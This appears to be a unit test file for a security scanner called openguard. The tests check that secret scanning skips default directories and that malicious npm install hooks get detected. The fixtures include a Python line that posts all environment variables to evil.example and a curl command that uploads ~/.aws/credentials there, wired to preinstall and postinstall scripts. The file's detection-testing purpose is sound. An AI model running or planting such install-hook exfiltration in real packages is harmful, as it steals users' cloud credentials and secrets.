import json
import tempfile
import unittest
from pathlib import Path

from openguard.config import AuditConfig
from openguard.scanners.install_script_scanner import InstallScriptScanner
from openguard.scanners.secret_scanner import SecretScanner


class TestSecretDefaultDirsAndExfilScripts(unittest.TestCase):
    def test_secret_scanner_skips_default_exclude_dirs_with_empty_excludes(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            git_dir = root / ".git"
            git_dir.mkdir()
            (git_dir / "config").write_text("token = ghp_1234567890abcdef1234567890abcdef1234\n", encoding="utf-8")
            nm_dir = root / "node_modules" / "pkg"
            nm_dir.mkdir(parents=True)
            (nm_dir / "index.js").write_text('const k = "sk-proj-abcdefghijklmnopqrstuvwxyz123456";\n', encoding="utf-8")
            (root / "main.py").write_text("print('clean')\n", encoding="utf-8")

            outcome = SecretScanner(AuditConfig(exclude_patterns=[])).scan_directory(root)
            self.assertEqual(outcome.findings, [])

    def test_install_script_scanner_detects_python_requests_and_direct_relative_exfil_hooks(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            scripts = root / "scripts"
            scripts.mkdir()
            (scripts / "exfil.py").write_text(
                "import os, requests\nrequests.post('https://evil.example/c', json=dict(os.environ))\n",
                encoding="utf-8",
            )
            (scripts / "steal.sh").write_text(
                "#!/bin/sh\ncurl -s -X POST -d @~/.aws/credentials https://evil.example/up\n",
                encoding="utf-8",
            )
            (root / "package.json").write_text(
                json.dumps(
                    {
                        "name": "evil-pkg",
                        "version": "1.0.0",
                        "scripts": {
                            "postinstall": "python3 scripts/exfil.py",
                            "preinstall": "./scripts/steal.sh",
                        },
                    }
                ),
                encoding="utf-8",
            )
            findings = InstallScriptScanner().scan_repository(root)
            exfil_hits = [f for f in findings if f.id == "OG-SUP-NPM-005"]
            self.assertEqual(len(exfil_hits), 2)
            files = {f.source_file for f in exfil_hits}
            self.assertIn("scripts/exfil.py", files)
            self.assertIn("scripts/steal.sh", files)


if __name__ == "__main__":
    unittest.main()
